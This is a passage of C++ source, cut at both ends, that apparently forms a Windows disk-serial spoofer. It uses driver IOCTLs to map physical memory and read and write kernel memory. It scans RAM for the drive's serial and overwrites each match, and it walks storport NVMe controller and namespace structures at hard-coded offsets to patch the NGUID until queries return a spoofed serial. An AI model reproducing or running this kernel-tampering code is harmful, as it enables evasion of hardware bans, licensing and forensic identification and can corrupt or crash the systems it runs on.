        LONG st = q(SystemExtendedHandleInformation, buf.data(), sz, &need);
        if (st == 0) break;
        if ((ULONG)st == 0xC0000004) { sz = need ? need + 0x10000 : sz * 2; if (sz > (128u << 20)) return 0; continue; }
        Log("FindFileObject: NtQuerySystemInformation status=0x%08lX", (unsigned long)st);
        return 0;
    }
    auto* hdr = (ULONG_PTR*)buf.data();
    ULONG_PTR n = hdr[0];
    auto* e = (HandleEntryEx*)(buf.data() + 2 * sizeof(ULONG_PTR));
    ULONG_PTR mypid = (ULONG_PTR)GetCurrentProcessId(), hv = (ULONG_PTR)h;
    for (ULONG_PTR i = 0; i < n; i++) {
        if (e[i].UniqueProcessId == mypid && e[i].HandleValue == hv) return (uint64_t)(uintptr_t)e[i].Object;
    }
    return 0;
}

static std::string DiskSerialProp(HANDLE h) {
    STORAGE_PROPERTY_QUERY q{}; q.PropertyId = StorageDeviceProperty; q.QueryType = PropertyStandardQuery;
    BYTE buf[1024] = {}; DWORD ret = 0;
    if (!DeviceIoControl(h, IOCTL_STORAGE_QUERY_PROPERTY, &q, sizeof(q), buf, sizeof(buf), &ret, nullptr)) return "";
    if (ret < sizeof(STORAGE_DEVICE_DESCRIPTOR)) return "";
    auto* d = (STORAGE_DEVICE_DESCRIPTOR*)buf;
    if (d->SerialNumberOffset == 0 || d->SerialNumberOffset >= ret) return "";
    return std::string((char*)buf + d->SerialNumberOffset);
}



static bool ParseNguidSerial(const std::string& str, uint8_t out[16]) {
    if (str.size() != 40 || str[4] != '_' || str.back() != '.') return false;
    std::string hx;
    for (char c : str) if ((c >= '0' && c <= '9') || (c >= 'a' && c <= 'f') || (c >= 'A' && c <= 'F')) hx += c;
    if (hx.size() != 32) return false;
    auto hv = [](char c) -> int { if (c <= '9') return c - '0'; c = (char)toupper(c); return c - 'A' + 10; };
    for (int i = 0; i < 16; i++) out[i] = (uint8_t)((hv(hx[i * 2]) << 4) | hv(hx[i * 2 + 1]));
    return true;
}

static uint32_t KGetPa(HANDLE dev, uint64_t va) {
    uint64_t in = va; uint8_t out[8] = {}; DWORD ret = 0;
    if (!DeviceIoControl(dev, 0xC350280C, &in, 8, out, 8, &ret, nullptr)) return 0;
    uint32_t pa = 0; memcpy(&pa, out, 4); return pa;
}

static bool SerialQuery(HANDLE h, std::string& out) {
    STORAGE_PROPERTY_QUERY q{}; q.PropertyId = StorageDeviceProperty; q.QueryType = PropertyStandardQuery;
    BYTE buf[1024] = {}; DWORD ret = 0;
    if (!DeviceIoControl(h, IOCTL_STORAGE_QUERY_PROPERTY, &q, sizeof(q), buf, sizeof(buf), &ret, nullptr)) return false;
    if (ret < sizeof(STORAGE_DEVICE_DESCRIPTOR)) return false;
    auto* d = (STORAGE_DEVICE_DESCRIPTOR*)buf;
    if (!d->SerialNumberOffset || d->SerialNumberOffset >= ret) return false;
    out.assign((char*)buf + d->SerialNumberOffset);
    return true;
}

// Scan all RAM via 0xc3502004 bulk maps for the serial string; patch hits one by one and re-query.
struct ScanJob {
    uint64_t a; uint64_t va; uint32_t safe; uint32_t firstPage;
    const std::string* serial;
    volatile LONG curPage; volatile LONG done;
};
static DWORD WINAPI ScanWorker(LPVOID lp) {
    ScanJob* j = (ScanJob*)lp;
    const char* nd = j->serial->data(); size_t nl = j->serial->size();
    uint32_t pages = (j->safe + 0xFFF) / 0x1000;
    std::vector<uint8_t> obuf(0x1000 + 128);
    size_t tail = 0;
    for (uint32_t pi = j->firstPage; pi < pages; pi++) {
        InterlockedExchange(&j->curPage, (LONG)pi);
        uint32_t off = pi * 0x1000;
        uint32_t want = (j->safe - off) < 0x1000 ? (j->safe - off) : 0x1000;
        SIZE_T got = 0;
        BOOL rd = ReadProcessMemory(GetCurrentProcess(), (const void*)(uintptr_t)(j->va + off), obuf.data() + tail, want, &got);
        if (!rd || got == 0) { tail = 0; continue; }
        size_t total = tail + (size_t)got;
        for (size_t k = 0; k + nl <= total; k++) {
            if (obuf[k] == (uint8_t)nd[0] && memcmp(&obuf[k], nd, nl) == 0) {
                if (g_serialHits.size() < 64) g_serialHits.push_back(j->a + off - tail + k);
            }
        }
        tail = (nl - 1) < total ? (nl - 1) : total;
        memmove(obuf.data(), obuf.data() + total - tail, tail);
    }
    InterlockedExchange(&j->done, 1);
    return 0;
}

// Scan RAM via 0xc3502004 bulk maps. Pages are read one at a time with ReadProcessMemory inside a worker
// thread with a timeout: poison pages (e.g. phys 0x280000 on these VMs) hang the read and the worker is
// abandoned while the scan continues from the next page on the same mapped view.
static int ScanPhysForSerial(HANDLE dev, HANDLE h, int driveIdx, const std::string& serial, const std::string& spoof) {
    if (serial.size() < 6) { Log("SCAN Drive%d: serial too short (%u chars) - physical scan skipped", driveIdx, (unsigned)serial.size()); return 0; }
    Log("SCAN Drive%d: searching physical RAM for '%s'", driveIdx, serial.c_str());
    uint32_t chunk = 0x100000;
    for (int attempt = 0; attempt < 3; attempt++) {
        DWORD e = 0; uint64_t tv = MapPhys(dev, 0x100000, chunk, e);
        if (tv) { UnmapPhys(dev, tv); break; }
        chunk >>= 4;
    }
    Log("SCAN Drive%d: chunk=0x%X", driveIdx, chunk);
    g_serialHits.clear();
    uint64_t scanned = 0; int mapFail = 0, hangs = 0, badChunks = 0;
    for (auto& r : g_ram) {
        uint64_t lo = (r.first + 0xFFFFULL) & ~0xFFFFULL, hi = (r.first + r.second) & ~0xFFFFULL;
        if (hi <= lo) continue;
        for (uint64_t a = lo; a < hi; a += chunk) {
            uint32_t len = (uint32_t)((hi - a) < chunk ? (hi - a) : chunk);
            DWORD e = 0; uint64_t va = MapPhys(dev, a, len, e);
            if (!va) { mapFail++; continue; }
            if (va < 0x10000 || va > 0x7FFFFFFFFFFFULL) { UnmapPhys(dev, va); mapFail++; continue; }
            uint32_t pages = (len + 0xFFF) / 0x1000, nextPage = 0; int leaksHere = 0; bool finished = false, leakView = false;
            while (nextPage < pages && leaksHere < 12) {
                ScanJob* job = new ScanJob{}; job->a = a; job->va = va; job->safe = len; job->firstPage = nextPage; job->serial = &serial;
                job->curPage = (LONG)nextPage; job->done = 0;
                HANDLE th = CreateThread(nullptr, 64 * 1024, ScanWorker, job, 0, nullptr);
                if (!th) { delete job; break; }
                DWORD w = WaitForSingleObject(th, 2000);
                if (w == WAIT_OBJECT_0) { finished = true; CloseHandle(th); delete job; break; }
                uint32_t stuck = (uint32_t)job->curPage;
                Log("SCAN Drive%d: page phys 0x%llX READ HANG -> thread abandoned", driveIdx, (unsigned long long)(a + (uint64_t)stuck * 0x1000));
                hangs++; leaksHere++; leakView = true; nextPage = stuck + 1; // job + thread leaked on purpose
            }
            if (!leakView) UnmapPhys(dev, va);
            if (!finished) badChunks++;
            scanned += len;
        }
    }
    Log("SCAN Drive%d: scanned=%lluMB hits=%u mapFail=%d hangs=%d badChunks=%d", driveIdx, (unsigned long long)(scanned >> 20), (unsigned)g_serialHits.size(), mapFail, hangs, badChunks);
    if (g_serialHits.empty()) return 0;
    int flipped = 0;
    for (size_t hi = 0; hi < g_serialHits.size(); hi++) {
        uint64_t pa = g_serialHits[hi]; uint64_t base = pa & ~(uint64_t)0xFFF;
        DWORD e = 0; uint64_t va = MapPhys(dev, base, 0x1000, e);
        if (!va) { LogF("SCANPATCH hit[%u] pa=0x%llX mapfail err=%lu", (unsigned)hi, (unsigned long long)pa, e); continue; }
        uint8_t* dst = (uint8_t*)(uintptr_t)(va + (pa - base));
        memcpy(dst, spoof.data(), spoof.size());
        UnmapPhys(dev, va);
        std::string after; bool qok = SerialQuery(h, after);
        if (qok && after == spoof) {
            Log("SCANPATCH hit[%u] pa=0x%llX -> query now='%s' => FLIPPED", (unsigned)hi, (unsigned long long)pa, after.c_str());
            flipped = 1; break;
        }
        LogF("SCANPATCH hit[%u] pa=0x%llX patched, query still='%s'", (unsigned)hi, (unsigned long long)pa, after.c_str());
    }
    if (!flipped) {
        std::string after; SerialQuery(h, after);
        Log("SCAN Drive%d: patched every hit, query still='%s' => none was the query source", driveIdx, after.c_str());
    }
    return flipped;
}

static void MatchPtrsToHits(HANDLE dev, const char* label, const std::vector<uint8_t>& eb) {
    if (g_serialHits.empty()) return;
    int checked = 0, matched = 0;
    for (size_t q = 0; q + 8 <= eb.size(); q += 8) {
        uint64_t v = *(const uint64_t*)(eb.data() + q);
        if (v < 0xFFFF800000000000ULL || v >= 0xFFFFF00000000000ULL) continue;
        if (checked >= 400) break;
        checked++;
        uint32_t pa = KGetPa(dev, v);
        if (!pa) continue;
        for (uint64_t hp : g_serialHits) {
            if ((uint32_t)(hp & 0xFFFFFFFFULL) == pa) {
                Log("PTRMAP %s ext+0x%llX -> va=0x%llX pa=0x%08X => MATCHES serial buffer (pa=0x%llX)", label, (unsigned long long)q, (unsigned long long)v, pa, (unsigned long long)hp);
                matched++;
                break;
            }
        }
    }
    Log("PTRMAP %s: ptrs_checked=%d matches=%d", label, checked, matched);
}


// storport NVMe chain (storport.pdb):
//   adapter DEVICE_OBJECT extension = _RAID_ADAPTER_EXTENSION (0x1880) followed by miniport _NVME_ADAPTER_EXTENSION
//   (_NVME_ADAPTER_EXTENSION+0x08 == adapter DeviceObject; +0x470 NVMeController)
//   _NVME_CONTROLLER: +0x18 NamespaceCount, +0x250 IdentifyControllerData, +0x278 NamespaceList (_STOR_LOCKED_LIST,
//   its List at +0x280); each _NVME_NAMESPACE_EXTENSION: +0x10 NvmeController, +0x38 NamespaceId,
//   +0xB0 IdentifyNamespaceData (NGUID at +0x68, EUI64 at +0x78 — read by StorBuildNVMeSerialNumber).

// Handle an object whose first dword is the storport NVMe tag 0x4E564144 (NVMe adapter) or 0x4E564E4D (namespace).
static void HandleNvmeController(HANDLE dev, HANDLE h, uint64_t ctrl, const std::string& serial, const std::string& spoof, bool& patched);

static void HandleNvmeNamespaceObj(HANDLE dev, HANDLE h, uint64_t nsExt, const char* label, const std::string& serial, const std::string& spoof, bool& patched) {
    uint8_t nb[0x2C0] = {};
    if (!KRead(dev, nsExt, nb, sizeof(nb))) return;
    uint64_t ins = *(const uint64_t*)(nb + 0xB0);
    Log("NVME_NS %s nsExt=0x%llX NvmeController(+0x10)=0x%llX NamespaceId=%u IdentifyNamespaceData(+0xB0)=0x%llX", label,
        (unsigned long long)nsExt, (unsigned long long)*(const uint64_t*)(nb + 0x10), *(const uint32_t*)(nb + 0x38), (unsigned long long)ins);
    if (!IsKernelVa(ins)) return;
    std::vector<uint8_t> idb(0x1000, 0);
    if (!KRead(dev, ins, idb.data(), (uint32_t)idb.size())) return;
    Log("NVME_NS IdentifyNamespaceData head64=[%s]", Hex(idb.data(), 64).c_str());
    Log("NVME_NS NGUID@+0x68=[%s] EUI64@+0x78=[%s]", Hex(idb.data() + 0x68, 16).c_str(), Hex(idb.data() + 0x78, 8).c_str());
    uint8_t ng[16], ngS[16];
    if (!ParseNguidSerial(serial, ng) || !ParseNguidSerial(spoof, ngS)) return;
    if (memcmp(idb.data() + 0x68, ng, 16) == 0) {
        bool w = KWrite(dev, ins + 0x68, ngS, 16);
        std::string after; bool qok = SerialQuery(h, after);
        bool good = qok && after == spoof;
        Log("NVME_NS PATCH NGUID ins+0x68=0x%llX write=%d requery='%s' => %s", (unsigned long long)(ins + 0x68), w ? 1 : 0, after.c_str(), good ? "PASS" : "FAIL");
        if (good) patched = true; else KWrite(dev, ins + 0x68, ng, 16);
    } else {
        Log("NVME_NS NGUID@+0x68 mismatch: want %02x%02x%02x%02x got %02x%02x%02x%02x", ng[0], ng[1], ng[2], ng[3], idb[0x68], idb[0x69], idb[0x6a], idb[0x6b]);
    }
}

static void HandleNvmeController(HANDLE dev, HANDLE h, uint64_t ctrl, const std::string& serial, const std::string& spoof, bool& patched) {
    if (!IsPoolVa(ctrl)) { Log("NVME_CTRL: 0x%llX is not a pool VA - rejected", (unsigned long long)ctrl); return; }
    std::vector<uint8_t> cb(0x700, 0);
    if (!KRead(dev, ctrl, cb.data(), (uint32_t)cb.size())) { Log("NVME_CTRL: KRead 0x%llX failed", (unsigned long long)ctrl); return; }
    uint64_t idc = *(const uint64_t*)(cb.data() + 0x250);
    Log("NVME_CTRL 0x%llX NamespaceCount=%u IdentifyControllerData(+0x250)=0x%llX NamespaceList.Flink(+0x280)=0x%llX",
        (unsigned long long)ctrl, *(const uint16_t*)(cb.data() + 0x18), (unsigned long long)idc, (unsigned long long)*(const uint64_t*)(cb.data() + 0x280));
    if (IsKernelVa(idc)) {
        uint8_t ic[0x80] = {};
        if (KRead(dev, idc, ic, sizeof(ic))) {
            char sn[21] = {}, mn[41] = {};
            memcpy(sn, ic + 4, 20); memcpy(mn, ic + 0x18, 40);
            Log("NVME_CTRL IdentifyController VID=%04X SSVID=%04X SN@+4='%s' MN@+0x18='%s'", *(const uint16_t*)ic, *(const uint16_t*)(ic + 2), sn, mn);
        }
    }
    uint64_t head = ctrl + 0x280, fl = *(const uint64_t*)(cb.data() + 0x280);
    for (int k = 0; k < 16 && IsKernelVa(fl) && fl != head && !patched; k++) {
        uint64_t next = 0;
        for (uint64_t entryOff : { 0x18ULL, 0x28ULL }) {
            uint64_t nsExt = fl - entryOff;
            uint8_t nb[0x2C0] = {};
            if (!IsKernelVa(nsExt) || !KRead(dev, nsExt, nb, sizeof(nb))) continue;
            if (*(const uint64_t*)(nb + 0x10) != ctrl) continue;
            HandleNvmeNamespaceObj(dev, h, nsExt, "ns-list", serial, spoof, patched);
            break;
        }
        if (!KRead64(dev, fl, next) || !next) break;
        fl = next;
    }
}

static void HandleNvmeTagged(HANDLE dev, HANDLE h, uint64_t obj, uint32_t tag, const char* label, const std::string& serial, const std::string& spoof, bool& patched) {
    if (tag == 0x4E564144) { // NVMe adapter object
        uint8_t ab[0x590] = {};
        if (!KRead(dev, obj, ab, sizeof(ab))) return;
        uint64_t devAt = *(const uint64_t*)(ab + 0x08), ctrl = *(const uint64_t*)(ab + 0x470);
        Log("NVME_TAG %s NVMeAdapter obj=0x%llX DeviceObject=0x%llX AdapterGuid=%08x-%04x-%04x NVMeController(+0x470)=0x%llX", label,
            (unsigned long long)obj, (unsigned long long)devAt, *(const uint32_t*)(ab + 0x408), *(const uint16_t*)(ab + 0x40c), *(const uint16_t*)(ab + 0x40e), (unsigned long long)ctrl);
        if (IsKernelVa(ctrl)) HandleNvmeController(dev, h, ctrl, serial, spoof, patched);
    } else if (tag == 0x4E564E4D) { // NVMe namespace object
        Log("NVME_TAG %s NvmeNamespace obj=0x%llX", label, (unsigned long long)obj);
        HandleNvmeNamespaceObj(dev, h, obj, "tag-ns", serial, spoof, patched);
    }
}

// Harvest kernel-VA pointers from a structure dump and look for tagged NVMe objects (read-only probing).
static void ScanPtrsForNvme(HANDLE dev, HANDLE h, const std::vector<uint8_t>& buf, size_t len, const char* label,
                            const std::string& serial, const std::string& spoof, bool& patched) {
    if (len > buf.size()) len = buf.size();
    int checked = 0, tags = 0;
    for (size_t q = 0; q + 8 <= len && checked < 600 && !patched; q += 8) {
        uint64_t v = *(const uint64_t*)(buf.data() + q);
        if (v < 0xFFFF800000000000ULL || v >= 0xFFFFF00000000000ULL || (v & 7)) continue;
        if (KGetPa(dev, v) == 0) continue;
        checked++;
        uint8_t t[0x40] = {};
        if (!KRead(dev, v, t, sizeof(t))) continue;
        uint32_t tag = *(const uint32_t*)t;
        if (tag == 0x4E564144 || tag == 0x4E564E4D) {
            tags++;
            Log("NVME_PTR %s +0x%llX -> 0x%llX tag=0x%08X", label, (unsigned long long)q, (unsigned long long)v, tag);
            HandleNvmeTagged(dev, h, v, tag, label, serial, spoof, patched);
        }
    }
    Log("NVME_PTR %s: checked=%d tagged=%d patched=%d", label, checked, tags, patched ? 1 : 0);
}


// storport .data (RVA 0x177000, size 0x1a38) holds circular LIST_ENTRY list heads. A head at H whose
// Flink points to pool entry E with Blink(E)==H links objects whose list entry sits at E:
//   _NVME_CONTROLLER.ListEntry +0x40 / AdapterListEntry +0x50 / StorMQAdapterListEntry +0x70
//   _NVME_NAMESPACE_EXTENSION.ListEntry +0x18 / NamespaceTableEntry +0x28
static void TryListEntryAsNvme(HANDLE dev, HANDLE h, uint64_t entry, uint64_t head, const std::string& serial, const std::string& spoof, bool& patched) {
    if (!IsKernelVa(entry)) return;
    // controller list entries
    for (uint64_t eo : { 0x40ULL, 0x50ULL, 0x70ULL }) {
        uint64_t obj = entry - eo;
        if (!IsKernelVa(obj)) continue;
        uint8_t cb[0x2C0] = {};
        if (!KRead(dev, obj, cb, sizeof(cb))) continue;
        uint64_t idc = *(const uint64_t*)(cb + 0x250), nsfl = *(const uint64_t*)(cb + 0x280), adap = *(const uint64_t*)(cb + 0x80);
        LogF("STORLIST entry 0x%llX eo+0x%llX: idc=0x%llX nsfl=0x%llX adap=0x%llX nsCount=%u", (unsigned long long)entry, (unsigned long long)eo, (unsigned long long)idc, (unsigned long long)nsfl, (unsigned long long)adap, *(const uint16_t*)(cb + 0x18));
        bool plausible = IsPoolVa(idc) && IsPoolVa(nsfl) && IsPoolVa(adap) && *(const uint16_t*)(cb + 0x18) >= 1 && *(const uint16_t*)(cb + 0x18) <= 0x100;
        if (plausible) {
            Log("STORLIST head=0x%llX entry=0x%llX -> _NVME_CONTROLLER 0x%llX (ListEntry+0x%llX) NamespaceCount=%u", (unsigned long long)head, (unsigned long long)entry, (unsigned long long)obj, (unsigned long long)eo, *(const uint16_t*)(cb + 0x18));
            HandleNvmeController(dev, h, obj, serial, spoof, patched);
            return;
        }
    }
    // namespace list entries
    for (uint64_t eo : { 0x18ULL, 0x28ULL }) {
        uint64_t obj = entry - eo;
        if (!IsKernelVa(obj)) continue;
        uint8_t nb[0x2C0] = {};
        if (!KRead(dev, obj, nb, sizeof(nb))) continue;
        uint64_t ctrl = *(const uint64_t*)(nb + 0x10), ins = *(const uint64_t*)(nb + 0xB0);
        LogF("STORLIST entry 0x%llX eo+0x%llX: ctrl=0x%llX ins=0x%llX nsid=%u", (unsigned long long)entry, (unsigned long long)eo, (unsigned long long)ctrl, (unsigned long long)ins, *(const uint32_t*)(nb + 0x38));
        if (IsPoolVa(ctrl) && IsPoolVa(ins) && *(const uint32_t*)(nb + 0x38) != 0 && *(const uint32_t*)(nb + 0x38) < 0x10000) {
            Log("STORLIST head=0x%llX entry=0x%llX -> _NVME_NAMESPACE_EXTENSION 0x%llX (entry+0x%llX) NvmeController=0x%llX", (unsigned long long)head, (unsigned long long)entry, (unsigned long long)obj, (unsigned long long)eo, (unsigned long long)ctrl);
            HandleNvmeNamespaceObj(dev, h, obj, "storlist", serial, spoof, patched);
            return;
        }
    }
}

static void ScanStorportDataForNvme(HANDLE dev, HANDLE h, const std::string& serial, const std::string& spoof) {
    if (!IsKernelVa(g_storportBase)) return;
    { uint32_t lfanew = 0; uint8_t h[0x40] = {}; if (KRead(dev, g_storportBase, h, sizeof(h))) { memcpy(&lfanew, h + 0x3C, 4); if (lfanew && lfanew < 0x1000) { uint8_t nt[0x60] = {}; if (KRead(dev, g_storportBase + lfanew, nt, sizeof(nt))) Log("STORPORT PE timestamp=0x%08X SizeOfImage=0x%X (file 0x184697DE/0x27D000)", *(const uint32_t*)(nt + 8), *(const uint32_t*)(nt + 0x50)); } } }
    const uint64_t dataAda = g_storportBase + 0x177000; const uint32_t dataLen = 0x1a38;
    std::vector<uint8_t> dd(dataLen, 0);
    if (!KRead(dev, dataAda, dd.data(), dataLen)) { Log("STORLIST: cannot read storport .data at 0x%llX", (unsigned long long)dataAda); return; }
    bool patched = false; int heads = 0, checked = 0;
    for (size_t q = 0; q + 8 <= dataLen && !patched; q += 8) {
        uint64_t e = *(const uint64_t*)(dd.data() + q);
        if (e < 0xFFFF800000000000ULL || e >= 0xFFFFF00000000000ULL || (e & 7)) continue;
        if (KGetPa(dev, e) == 0) continue;
        checked++;
        uint64_t blink = 0;
        if (!KRead64(dev, e + 8, blink)) continue;
        uint64_t head = dataAda + q;
        if (blink != head) continue;
        heads++;
        LogF("STORLIST candidate head 0x%llX (rva 0x%llX) entry 0x%llX", (unsigned long long)head, (unsigned long long)(0x177000 + q), (unsigned long long)e);
        TryListEntryAsNvme(dev, h, e, head, serial, spoof, patched);
    }
    Log("STORLIST scan: ptrs_checked=%d circular_heads=%d patched=%d", checked, heads, patched ? 1 : 0);
}

static bool ProbeNvmeAdapterChain(HANDLE dev, HANDLE h, const char* label, int di, uint64_t devObj, uint64_t ext,
                                  const std::vector<uint8_t>& aeb, const std::string& serial, const std::string& spoof) {
    if (aeb.size() < 0x1880 + 0x590) return false;
    // _RAID_ADAPTER_EXTENSION (+0x178) -> _RAID_MINIPORT -> PrivateDeviceExt (+0xF0) -> _RAID_HW_DEVICE_EXT
    // -> HwDeviceExtension at +0x10 = miniport adapter extension (_NVME_ADAPTER_EXTENSION, 0x590 bytes)
    uint64_t pde = *(const uint64_t*)(aeb.data() + 0x178 + 0xF0);
    Log("NVMEADAPT %s[%d] ext=0x%llX RAID_MINIPORT.PrivateDeviceExt(ext+0x268)=0x%llX", label, di, (unsigned long long)ext, (unsigned long long)pde);
    if (!IsKernelVa(pde)) return false;
    // locate the miniport adapter extension by its self-reference: _NVME_ADAPTER_EXTENSION.DeviceObject (+0x08) == adapter devobj
    uint8_t pd[0x200] = {};
    if (!KRead(dev, pde, pd, sizeof(pd))) { Log("NVMEADAPT: KRead PrivateDeviceExt 0x%llX failed", (unsigned long long)pde); return false; }
    LogF("NVMEADAPT pde dump 0x100: %s", Hex(pd, 0x100).c_str());
    uint64_t meVa = 0;
    for (size_t q = 0; q + 8 <= sizeof(pd); q += 8) {
        if (*(uint64_t*)(pd + q) == devObj) { meVa = pde + q - 8; break; }
    }
    Log("NVMEADAPT %s[%d] devobj self-ref scan in PrivateDeviceExt -> ext candidate 0x%llX", label, di, (unsigned long long)meVa);
    if (!meVa) return false;
    std::vector<uint8_t> me(0x590, 0);
    if (!KRead(dev, meVa, me.data(), (uint32_t)me.size())) { Log("NVMEADAPT: KRead candidate ext 0x%llX failed", (unsigned long long)meVa); return false; }
    uint64_t devAt = *(const uint64_t*)(me.data() + 0x08);
    Log("NVMEADAPT %s[%d] HwDeviceExtension=0x%llX ObjectType=%u DeviceObject=0x%llX (want 0x%llX) AdapterGuid=%08x-%04x-%04x", label, di,
        (unsigned long long)meVa, *(const uint32_t*)me.data(), (unsigned long long)devAt, (unsigned long long)devObj,
        *(const uint32_t*)(me.data() + 0x408), *(const uint16_t*)(me.data() + 0x40c), *(const uint16_t*)(me.data() + 0x40e));
    if (devAt != devObj) return false;
    uint64_t ctrl = *(const uint64_t*)(me.data() + 0x470);
    Log("NVMEADAPT %s[%d] _NVME_ADAPTER_EXTENSION NVMeController(+0x470)=0x%llX", label, di, (unsigned long long)ctrl);
    if (!IsKernelVa(ctrl)) return false;
    std::vector<uint8_t> cb(0x700, 0);
    if (!KRead(dev, ctrl, cb.data(), (uint32_t)cb.size())) { Log("NVME_CTRL: KRead controller 0x%llX failed", (unsigned long long)ctrl); return false; }
    uint64_t idc = *(const uint64_t*)(cb.data() + 0x250);
    Log("NVME_CTRL 0x%llX NamespaceCount=%u IdentifyControllerData(+0x250)=0x%llX NamespaceList.Flink(+0x280)=0x%llX",
        (unsigned long long)ctrl, *(const uint16_t*)(cb.data() + 0x18), (unsigned long long)idc, (unsigned long long)*(const uint64_t*)(cb.data() + 0x280));
    if (IsKernelVa(idc)) {
        uint8_t ic[0x80] = {};
        if (KRead(dev, idc, ic, sizeof(ic))) {
            char sn[21] = {}, mn[41] = {};
            memcpy(sn, ic + 4, 20); memcpy(mn, ic + 0x18, 40);
            Log("NVME_CTRL IdentifyController VID=%04X SSVID=%04X SN@+4='%s' MN@+0x18='%s'", *(const uint16_t*)ic, *(const uint16_t*)(ic + 2), sn, mn);
        }
    }
    uint64_t head = ctrl + 0x280;
    uint64_t fl = *(const uint64_t*)(cb.data() + 0x280);
    for (int k = 0; k < 16 && IsKernelVa(fl) && fl != head; k++) {
        uint64_t next = 0;
        for (uint64_t entryOff : { 0x18ULL, 0x28ULL }) {
            uint64_t nsExt = fl - entryOff;
            if (!IsKernelVa(nsExt)) continue;
            uint8_t nb[0x2C0] = {};
            if (!KRead(dev, nsExt, nb, sizeof(nb))) continue;
            if (*(const uint64_t*)(nb + 0x10) != ctrl) continue;
            uint64_t ins = *(const uint64_t*)(nb + 0xB0);
            Log("NVME_NS %s[%d] nsExt=0x%llX (entry@+0x%llX) NamespaceId=%u IdentifyNamespaceData(+0xB0)=0x%llX", label, di,
                (unsigned long long)nsExt, (unsigned long long)entryOff, *(const uint32_t*)(nb + 0x38), (unsigned long long)ins);
            if (IsKernelVa(ins)) {
                std::vector<uint8_t> idb(0x1000, 0);
                if (KRead(dev, ins, idb.data(), (uint32_t)idb.size())) {
                    Log("NVME_NS IdentifyNamespaceData head64=[%s]", Hex(idb.data(), 64).c_str());
                    Log("NVME_NS NGUID@+0x68=[%s] EUI64@+0x78=[%s]", Hex(idb.data() + 0x68, 16).c_str(), Hex(idb.data() + 0x78, 8).c_str());
                    uint8_t ng[16], ngS[16];
                    if (ParseNguidSerial(serial, ng) && ParseNguidSerial(spoof, ngS)) {
                        if (memcmp(idb.data() + 0x68, ng, 16) == 0) {
                            bool w = KWrite(dev, ins + 0x68, ngS, 16);
                            std::string after; bool qok = SerialQuery(h, after);
                            bool good = qok && after == spoof;
                            Log("NVME_NS PATCH NGUID ins+0x68=0x%llX write=%d requery='%s' => %s", (unsigned long long)(ins + 0x68), w ? 1 : 0, after.c_str(), good ? "PASS" : "FAIL");
                            if (good) return true;
                            KWrite(dev, ins + 0x68, ng, 16);
                        } else {
                            Log("NVME_NS NGUID@+0x68 mismatch: want %02x%02x%02x%02x got %02x%02x%02x%02x", ng[0], ng[1], ng[2], ng[3], idb[0x68], idb[0x69], idb[0x6a], idb[0x6b]);
                        }
                    }
                }
            }
            break;
        }
        if (!KRead64(dev, fl, next) || !next) break;
        fl = next;
    }
    return false;
}

static void DumpDeviceCtx(HANDLE dev, uint64_t devObjVa, int depth) {
    for (int d = 0; d < depth && IsKernelVa(devObjVa); d++) {
        uint8_t dobj[0x60]; if (!KRead(dev, devObjVa, dobj, sizeof(dobj))) { Log("DISK: KRead DEVICE_OBJECT 0x%llX failed", (unsigned long long)devObjVa); return; }
        uint16_t type = *(uint16_t*)(dobj + 0x00), size = *(uint16_t*)(dobj + 0x02);
        uint64_t driverObj = *(uint64_t*)(dobj + 0x08), attached = *(uint64_t*)(dobj + 0x18), ext = *(uint64_t*)(dobj + 0x40);
        uint32_t devType = *(uint32_t*)(dobj + 0x48);
        uint64_t drvStart = 0; uint32_t drvSize = 0; wchar_t drvName[64] = {};
        if (IsKernelVa(driverObj)) {
            uint8_t drv[0x80];
            if (KRead(dev, driverObj, drv, sizeof(drv))) {
                drvStart = *(uint64_t*)(drv + 0x18); drvSize = *(uint32_t*)(drv + 0x20);
                uint16_t nl = *(uint16_t*)(drv + 0x38); uint64_t nb = *(uint64_t*)(drv + 0x40);
                if (nl > 0 && nl <= 120 && IsKernelVa(nb)) KRead(dev, nb, drvName, nl);
            }
        }
        Log("DISK devobj[%d] va=0x%llX type=%u size=0x%X devType=0x%X driver=0x%llX start=0x%llX size=0x%X name='%s' attached=0x%llX ext=0x%llX",
            d, (unsigned long long)devObjVa, type, size, devType, (unsigned long long)driverObj, (unsigned long long)drvStart, drvSize, W2U(drvName).c_str(), (unsigned long long)attached, (unsigned long long)ext);
        devObjVa = attached;
    }
}

static void SearchExtForSerial(HANDLE dev, uint64_t extVa, const char* label, const std::string& serial) {
    if (!IsKernelVa(extVa)) { Log("DISK %s ext invalid", label); return; }
    const uint32_t EXT_LEN = 0x1000;
    std::vector<uint8_t> ext(EXT_LEN, 0);
    if (!KRead(dev, extVa, ext.data(), EXT_LEN)) { Log("DISK %s KRead ext 0x%llX failed", label, (unsigned long long)extVa); return; }
    auto hits = FindAll(ext, serial);
    // utf16 variant
    std::string wser; for (char c : serial) { wser += c; wser += '\0'; }
    auto whit = FindAll(ext, wser);
    Log("DISK %s ext=0x%llX serial='%s' ascii_hits=%u utf16_hits=%u", label, (unsigned long long)extVa, serial.c_str(), (unsigned)hits.size(), (unsigned)whit.size());
    for (size_t h : hits) {
        size_t lo = h > 0x40 ? h - 0x40 : 0; size_t hi = std::min<size_t>(ext.size(), h + serial.size() + 0x20);
        LogF("EXT[HIT ascii +0x%llX] ctx: %s", (unsigned long long)h, Hex(&ext[lo], hi - lo).c_str());
    }
    for (size_t h : whit) {
        size_t lo = h > 0x40 ? h - 0x40 : 0; size_t hi = std::min<size_t>(ext.size(), h + wser.size() + 0x20);
        LogF("EXT[HIT utf16 +0x%llX] ctx: %s", (unsigned long long)h, Hex(&ext[lo], hi - lo).c_str());
    }
    // dump first 0x100 bytes for layout reference
    LogF("EXT[dump 0x100] %s", Hex(ext.data(), 0x100).c_str());
}

static std::string TrimSpaces(const std::string& s) {
    size_t a = 0, b = s.size();
    while (a < b && (s[a] == ' ' || s[a] == 0)) a++;
    while (b > a && (s[b - 1] == ' ' || s[b - 1] == 0)) b--;
    return s.substr(a, b - a);
}

static void ExploreLowerStack(HANDLE dev, int i, HANDLE h, uint64_t lowerPdo, const std::string& serial,
                              const std::string& dVendor, const std::string& dProduct, const std::string& dRev) {
    std::string spoof = SpoofSameLen(serial);
    auto probeOne = [&](uint64_t devObj, const char* label) -> bool {
        if (!IsKernelVa(devObj)) return false;
        uint8_t dobj[0x60];
        if (!KRead(dev, devObj, dobj, sizeof(dobj))) { Log("LOWER %s devobj 0x%llX unreadable", label, (unsigned long long)devObj); return false; }
        uint64_t ext = *(uint64_t*)(dobj + 0x40);
        uint64_t drv = *(uint64_t*)(dobj + 0x08), att = *(uint64_t*)(dobj + 0x18);
        char drvName[64] = {}; uint64_t drvStart = 0;
